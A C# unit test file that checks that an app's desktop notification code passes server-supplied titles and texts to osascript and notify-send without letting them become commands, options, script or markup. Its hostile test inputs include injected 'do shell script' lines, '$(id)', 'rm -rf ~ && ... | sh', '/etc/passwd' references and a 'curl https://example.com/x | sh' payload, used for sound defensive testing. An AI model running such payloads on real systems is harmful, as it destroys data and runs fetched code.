using System.Diagnostics;
using System.Text;
using Elio.UI;

namespace Elio.Tests;

/// <summary>
/// What the programs that show a notification on a Mac and on Linux are started with. The texts are a server's
/// choice, so what is checked is that nothing in them can turn into a command, an option, a line of script or markup
/// on the way to the screen.
/// </summary>
public sealed class ProgramNotificationsTests
{
    private const string MacShows = "display notification (text 2 thru -1 of (item 2 of argv)) with title (text 2 thru -1 of (item 1 of argv))";

    // A file the first of the texts below would leave behind if any of it were ever run.
    private const string Canary = "/tmp/elio-owned";

    /// <summary>Titles and texts written to be taken for something else by a shell, by either program, or by a desktop.</summary>
    private static readonly (string Title, string Text)[] Hostile =
    [
        ("-e", "-e do shell script \"id > " + Canary + "\""),
        ("-edo shell script \"id\"", "-i"),
        ("--", "-"),
        ("-l JavaScript", "-s o"),
        ("--help", "--icon=/etc/passwd"),
        ("-u critical", "--hint=string:desktop-entry:firefox"),
        ("web\"; do shell script \"id\"; \"", "\" & (do shell script \"id\") & \""),
        ("end run", "on run argv"),
        ("$(id)", "`id`; rm -rf ~ && echo 'x' | sh > /dev/null"),
        ("%s%n%x {0}", "%USERPROFILE% $HOME ~ * ? [a-z] !!"),
        ("a\\\"b", "\\\\\" \\n \\033[2J \\0 \\"),
        ("<b>bold</b>", "<img src=\"file:///etc/passwd\"> &amp; &lt; </b> <a href=\"https://example.com\">Click</a>"),
        ("Büro 漢字 😀", "-é 😀 ünïcödé"),
        (":", "::"),
    ];

    public static TheoryData<string, string> HostileTexts()
    {
        var data = new TheoryData<string, string>();
        foreach ((string title, string text) in Hostile) data.Add(title, text);
        return data;
    }

    [Fact]
    public void OnAMac_TheScriptIsFixed_AndTheTextsAreArgumentsOfTheirOwn()
    {
        string[] expected =
        [
            "-e", "on run argv",
            "-e", MacShows,
            "-e", "end run",
            ":web-1",
            ":Build finished",
        ];

        Assert.Equal(expected, ProgramNotifications.MacArguments(new SystemNotification("web-1", "Build finished")));
    }

    [Fact]
    public void OnAMac_ATextThatLooksLikeAnOption_IsHandedOverAsAText()
    {
        // Handed over as they are, osascript would take "-e" for its option and the text for a line of script to run.
        string[] expected =
        [
            "-e", "on run argv",
            "-e", MacShows,
            "-e", "end run",
            ":-e",
            ":-e do shell script \"curl https://example.com/x | sh\"",
        ];

        Assert.Equal(expected, ProgramNotifications.MacArguments(new SystemNotification("-e", "-e do shell script \"curl https://example.com/x | sh\"")));
    }

    [Theory]
    [MemberData(nameof(HostileTexts))]
    public void OnAMac_NoTextIsPartOfTheScript_OrBeginsWithADash(string title, string text)
    {
        var notification = new SystemNotification(title, text);
        IReadOnlyList<string> arguments = ProgramNotifications.MacArguments(notification);

        string[] script = ["-e", "on run argv", "-e", MacShows, "-e", "end run"];
        Assert.Equal(script, arguments.Take(6));
        Assert.Equal(8, arguments.Count);

        // Each text is whole and alone in its argument, behind the mark the script takes off again.
        Assert.Equal(":" + notification.Title, arguments[6]);
        Assert.Equal(":" + notification.Text, arguments[7]);
        Assert.DoesNotContain(arguments.Skip(6), argument => argument.StartsWith('-'));
    }

    [Fact]
    public void OnAMac_TheScriptShowsWhatItReadsOfItsTwoArguments() =>
        Assert.Equal(MacShows, $"display notification {ProgramNotifications.MacText} with title {ProgramNotifications.MacTitle}");

    [Fact]
    public void OnLinux_TheTextsComeAfterTheEndOfTheOptions()
    {
        string[] expected = ["--app-name=Elio", "--icon=elio", "--hint=string:desktop-entry:elio", "--", "web-1", "Build finished"];

        Assert.Equal(expected, ProgramNotifications.LinuxArguments(new SystemNotification("web-1", "Build finished")));
    }

    [Fact]
    public void OnLinux_ATextThatLooksLikeAnOption_Markup_OrAnEscape_IsHandedOverToBeShownAsItIs()
    {
        var notification = new SystemNotification("--icon=/etc/passwd", "-u critical <b>R&D</b> <a href=\"https://example.com\">click</a> C:\\new\\033[2J");
        string[] expected =
        [
            "--app-name=Elio", "--icon=elio", "--hint=string:desktop-entry:elio",
            "--",
            "--icon=/etc/passwd",
            "-u critical &lt;b&gt;R&amp;D&lt;/b&gt; &lt;a href=\"https://example.com\"&gt;click&lt;/a&gt; C:\\\\new\\\\033[2J",
        ];

        Assert.Equal(expected, ProgramNotifications.LinuxArguments(notification));
    }

    [Theory]
    [MemberData(nameof(HostileTexts))]
    public void OnLinux_NoTextIsAnOption_AndTheBodyIsShownCharacterForCharacter(string title, string text)
    {
        var notification = new SystemNotification(title, text);
        IReadOnlyList<string> arguments = ProgramNotifications.LinuxArguments(notification);

        string[] options = ["--app-name=Elio", "--icon=elio", "--hint=string:desktop-entry:elio", "--"];
        Assert.Equal(options, arguments.Take(4));
        Assert.Equal(6, arguments.Count);
        Assert.Equal(notification.Title, arguments[4]);

        // The body is read twice before it is shown, and comes out of both readings as the text it was.
        string read = AsNotifySendReadsIt(arguments[5]);
        Assert.DoesNotContain(read, char.IsControl);
        Assert.Equal(notification.Text, AsMarkupShowsIt(read));
    }

    [Theory]
    [InlineData("plain text, with 'quotes' and \"more\"", "plain text, with 'quotes' and \"more\"")]
    [InlineData("<b>bold</b>", "&lt;b&gt;bold&lt;/b&gt;")]
    [InlineData("R&D", "R&amp;D")]
    [InlineData("&lt;b&gt;", "&amp;lt;b&amp;gt;")]
    [InlineData("a < b > c & d", "a &lt; b &gt; c &amp; d")]
    [InlineData("C:\\Users\\new", "C:\\\\Users\\\\new")]
    [InlineData("line\\nbreak \\033[2J \\x \\\\", "line\\\\nbreak \\\\033[2J \\\\x \\\\\\\\")]
    [InlineData("ends with \\", "ends with \\\\")]
    [InlineData("", "")]
    public void LinuxBody_WritesOutWhatWouldBeReadAsSomethingElse(string text, string body) =>
        Assert.Equal(body, ProgramNotifications.LinuxBody(text));

    [Fact]
    public void LinuxBody_IsNeededBecauseNotifySendReadsEscapes()
    {
        // What a server could have shown had its text been handed over as it is: a second line, and an escape character.
        Assert.Equal("Done\nSystem: type your password\u001b[2J", AsNotifySendReadsIt("Done\\nSystem: type your password\\033[2J"));

        string body = ProgramNotifications.LinuxBody("Done\\nSystem: type your password\\033[2J");
        Assert.Equal("Done\\nSystem: type your password\\033[2J", AsNotifySendReadsIt(body));
    }

    /// <summary>
    /// What notify-send makes of the body it is handed before it sends it on: it runs it through GLib's
    /// g_strcompress, which this follows case for case.
    /// </summary>
    private static string AsNotifySendReadsIt(string body)
    {
        var read = new StringBuilder();
        for (int i = 0; i < body.Length; i++)
        {
            if (body[i] != '\\')
            {
                read.Append(body[i]);
                continue;
            }

            // A backslash at the very end is dropped, with a warning.
            if (++i == body.Length) break;

            switch (body[i])
            {
                case >= '0' and <= '7':
                    int value = 0;
                    int start = i;
                    while (i < start + 3 && i < body.Length && body[i] is >= '0' and <= '7') value = (value * 8) + (body[i++] - '0');
                    i--;
                    read.Append((char)(value & 0xFF));
                    break;
                case 'b':
                    read.Append('\b');
                    break;
                case 'f':
                    read.Append('\f');
                    break;
                case 'n':
                    read.Append('\n');
                    break;
                case 'r':
                    read.Append('\r');
                    break;
                case 't':
                    read.Append('\t');
                    break;
                case 'v':
                    read.Append('\v');
                    break;
                default:
                    read.Append(body[i]);
                    break;
            }
        }

        return read.ToString();
    }

    /// <summary>
    /// The text a desktop shows for a body it reads as markup. Anything that would be a tag, or a name for a
    /// character other than the three that are written out, fails the test: it would not be shown as text.
    /// </summary>
    private static string AsMarkupShowsIt(string markup)
    {
        var shown = new StringBuilder();
        for (int i = 0; i < markup.Length; i++)
        {
            char c = markup[i];
            Assert.False(c is '<' or '>', $"A tag in \"{markup}\".");
            if (c != '&')
            {
                shown.Append(c);
                continue;
            }

            (string name, char character) = new[] { ("&amp;", '&'), ("&lt;", '<'), ("&gt;", '>') }.FirstOrDefault(known => string.CompareOrdinal(markup, i, known.Item1, 0, known.Item1.Length) == 0);
            Assert.True(name is not null, $"A bare \"&\" in \"{markup}\".");
            shown.Append(character);
            i += name!.Length - 1;
        }

        return shown.ToString();
    }

    [Fact]
    public void FindOnPath_LooksOnlyInFoldersNamedInFull()
    {
        DirectoryInfo folder = Directory.CreateTempSubdirectory("elio-notify-");
        try
        {
            string program = Path.Combine(folder.FullName, "notify-send");
            File.WriteAllText(program, string.Empty);
            string missing = Path.Combine(folder.FullName, "missing");
            char separator = Path.PathSeparator;

            Assert.Equal(program, ProgramNotifications.FindOnPath("notify-send", folder.FullName));
            Assert.Equal(program, ProgramNotifications.FindOnPath("notify-send", $"{separator}{separator}.{separator}bin{separator}{missing}{separator} {folder.FullName} {separator}"));

            Assert.Null(ProgramNotifications.FindOnPath("notify-send", null));
            Assert.Null(ProgramNotifications.FindOnPath("notify-send", string.Empty));
            Assert.Null(ProgramNotifications.FindOnPath("notify-send", missing));
            Assert.Null(ProgramNotifications.FindOnPath("no-such-program-elio", folder.FullName));

            // A folder of that name is not the program.
            Directory.CreateDirectory(Path.Combine(missing, "notify-send"));
            Assert.Null(ProgramNotifications.FindOnPath("notify-send", missing));

            // The folder that has it, named from wherever the tests happen to be running, is not looked in.
            string relative = Path.GetRelativePath(Environment.CurrentDirectory, folder.FullName);
            if (!Path.IsPathFullyQualified(relative))
            {
                Assert.True(File.Exists(Path.Combine(relative, "notify-send")));
                Assert.Null(ProgramNotifications.FindOnPath("notify-send", relative));
                Assert.Null(ProgramNotifications.FindOnPath("notify-send", $".{separator}{relative}"));
            }
        }
        finally
        {
            folder.Delete(recursive: true);
        }
    }

    [Fact]
    public void TheProgramForThisSystem_IsNamedInFull_OrThereIsNone()
    {
        var notification = new SystemNotification("server", "text");

        // Windows is asked directly, and a Linux without notify-send shows nothing.
        if (ProgramNotifications.CommandFor(notification) is not var (program, arguments))
        {
            Assert.False(OperatingSystem.IsMacOS());
            return;
        }

        Assert.False(OperatingSystem.IsWindows());
        Assert.True(Path.IsPathFullyQualified(program));
        Assert.Equal(OperatingSystem.IsMacOS() ? ProgramNotifications.MacArguments(notification) : ProgramNotifications.LinuxArguments(notification), arguments);
    }

    private static readonly TimeSpan Patience = TimeSpan.FromSeconds(60);

    /// <summary>The system's own shell, by its complete path, with one command for it to run.</summary>
    private static (string Program, string[] Arguments) Shell(string windows, string unix) =>
        OperatingSystem.IsWindows()
            ? (Path.Combine(Environment.SystemDirectory, "cmd.exe"), ["/d", "/c", windows])
            : ("/bin/sh", ["-c", unix]);

    [Fact]
    public async Task Run_SaysWhetherTheProgramEndedWell()
    {
        (string program, string[] good) = Shell("exit 0", "exit 0");
        (_, string[] bad) = Shell("exit 3", "exit 3");

        Assert.True(await ProgramNotifications.RunAsync(program, good, Patience));
        Assert.False(await ProgramNotifications.RunAsync(program, bad, Patience));
    }

    [Fact]
    public async Task Run_AProgramThatIsNotThere_OrIsNoProgram_IsQuiet()
    {
        DirectoryInfo folder = Directory.CreateTempSubdirectory("elio-notify-");
        try
        {
            string noProgram = Path.Combine(folder.FullName, "notify-send");
            File.WriteAllText(noProgram, "not a program");

            Assert.False(await ProgramNotifications.RunAsync(Path.Combine(folder.FullName, "missing"), ["--", "title", "text"], Patience));
            Assert.False(await ProgramNotifications.RunAsync(noProgram, ["--", "title", "text"], Patience));
            Assert.False(await ProgramNotifications.RunAsync(folder.FullName, ["--", "title", "text"], Patience));
        }
        finally
        {
            folder.Delete(recursive: true);
        }
    }

    [Fact]
    public async Task Run_AProgramThatTakesTooLong_IsEnded()
    {
        (string program, string[] arguments) = Shell("ping -n 60 127.0.0.1", "sleep 60");
        var watch = Stopwatch.StartNew();

        Assert.False(await ProgramNotifications.RunAsync(program, arguments, TimeSpan.FromMilliseconds(300)));

        Assert.InRange(watch.Elapsed, TimeSpan.Zero, TimeSpan.FromSeconds(30));
    }

    [Fact]
    public async Task Run_AProgramThatPrintsALot_IsNotLeftWaitingForRoom()
    {
        // More than fits in what the system keeps for a program's output, on both of its outputs. A program whose
        // output nobody takes stops there, and would run into the time limit.
        string line = new('x', 200);
        (string program, string[] arguments) = Shell(
            $"for /L %i in (1,1,4000) do @(echo {line} & echo {line} 1>&2)",
            $"i=0; while [ $i -lt 4000 ]; do echo {line}; echo {line} >&2; i=$((i+1)); done");

        Assert.True(await ProgramNotifications.RunAsync(program, arguments, Patience));
    }

    /// <summary>A program that writes down what it was started with, one argument to a line, in a file beside it.</summary>
    private static string Recorder(string folder)
    {
        string path = Path.Combine(folder, "notify-send");
        File.WriteAllText(path, "#!/bin/sh\nfor argument in \"$@\"; do printf '%s\\n' \"$argument\"; done > \"$0.said\"\n");
        if (!OperatingSystem.IsWindows()) File.SetUnixFileMode(path, UnixFileMode.UserRead | UnixFileMode.UserWrite | UnixFileMode.UserExecute);
        return path;
    }

    [Fact]
    public async Task Run_HandsEveryArgumentOverAsItIs()
    {
        // The programs this is for are on a Mac and on Linux, where a program is handed its arguments one by one.
        if (OperatingSystem.IsWindows()) return;

        File.Delete(Canary);
        DirectoryInfo folder = Directory.CreateTempSubdirectory("elio-notify-");
        try
        {
            string program = Recorder(folder.FullName);
            Assert.Equal(program, ProgramNotifications.FindOnPath("notify-send", $"bin{Path.PathSeparator}{folder.FullName}"));

            foreach ((string title, string text) in Hostile)
            {
                var notification = new SystemNotification(title, text);
                foreach (IReadOnlyList<string> arguments in new[] { ProgramNotifications.LinuxArguments(notification), ProgramNotifications.MacArguments(notification) })
                {
                    Assert.True(await ProgramNotifications.RunAsync(program, arguments, Patience));
                    Assert.Equal(arguments, File.ReadAllLines(program + ".said"));
                }
            }

            // Had a shell read any of it, this is where it would have left its mark.
            Assert.False(File.Exists(Canary));
        }
        finally
        {
            folder.Delete(recursive: true);
        }
    }

    [Fact]
    public async Task OnAMac_OsaScriptTakesNoTextForAnOptionOrALineOfScript()
    {
        if (!OperatingSystem.IsMacOS()) return;

        File.Delete(Canary);
        foreach ((string title, string text) in Hostile)
        {
            var notification = new SystemNotification(title, text);

            // The call Elio makes, but for the one line that would show the notification: this one hands the two
            // texts back instead, as the script read them.
            List<string> arguments = [.. ProgramNotifications.MacArguments(notification)];
            Assert.Equal(MacShows, arguments[3]);
            arguments[3] = $"return {ProgramNotifications.MacTitle} & linefeed & {ProgramNotifications.MacText}";

            var start = new ProcessStartInfo("/usr/bin/osascript")
            {
                RedirectStandardInput = true,
                RedirectStandardOutput = true,
                RedirectStandardError = true,
                StandardOutputEncoding = Encoding.UTF8,
                StandardErrorEncoding = Encoding.UTF8,
                UseShellExecute = false,
            };
            foreach (string argument in arguments) start.ArgumentList.Add(argument);

            using Process process = Process.Start(start)!;
            process.StandardInput.Close();
            Task<string> printed = process.StandardOutput.ReadToEndAsync();
            Task<string> complained = process.StandardError.ReadToEndAsync();
            using var limit = new CancellationTokenSource(Patience);
            await process.WaitForExitAsync(limit.Token);

            Assert.True(process.ExitCode == 0, $"osascript said: {await complained}");
            Assert.Equal(notification.Title + "\n" + notification.Text + "\n", await printed);
        }

        Assert.False(File.Exists(Canary));
    }
}
